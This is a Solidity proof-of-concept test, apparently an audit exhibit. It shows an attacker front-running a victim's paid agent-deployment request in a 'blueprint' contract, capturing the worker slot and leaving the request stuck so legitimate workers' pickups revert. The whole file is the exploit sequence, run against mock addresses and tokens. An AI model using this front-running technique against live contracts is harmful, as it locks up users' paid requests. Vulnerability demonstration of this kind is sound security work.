// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_446_L03_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xBAD);
    address internal worker1 = address(0x1111);
    address internal worker2 = address(0x2222);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578));

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createPaidRequest(bytes32 pid) private returns (bytes32 req) {
        vm.prank(victim);
        req = blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "https://server.example",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();

        // Legitimate request A: worker1 successfully picks it up before the attack.
        bytes32 reqA = _createPaidRequest(bytes32(uint256(1)));
        vm.prank(worker1);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (bytes32(uint256(1)), reqA))
        );
        assertTrue(okBefore, "legitimate pickup before attack failed");

        // Victim creates paid request B.
        bytes32 reqB = _createPaidRequest(bytes32(uint256(2)));

        // Attacker front-runs and picks up the paid request.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(bytes32(uint256(2)), reqB);

        // Fresh legitimate worker pickup of B now reverts.
        vm.prank(worker2);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (bytes32(uint256(2)), reqB))
        );
        assertFalse(okAfter, "fresh legitimate pickup after attack should revert");

        (BlueprintCore.Status status, address deployWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "request not stuck in Pickup");
        assertEq(deployWorker, attacker, "attacker did not capture pickup address");
    }
}
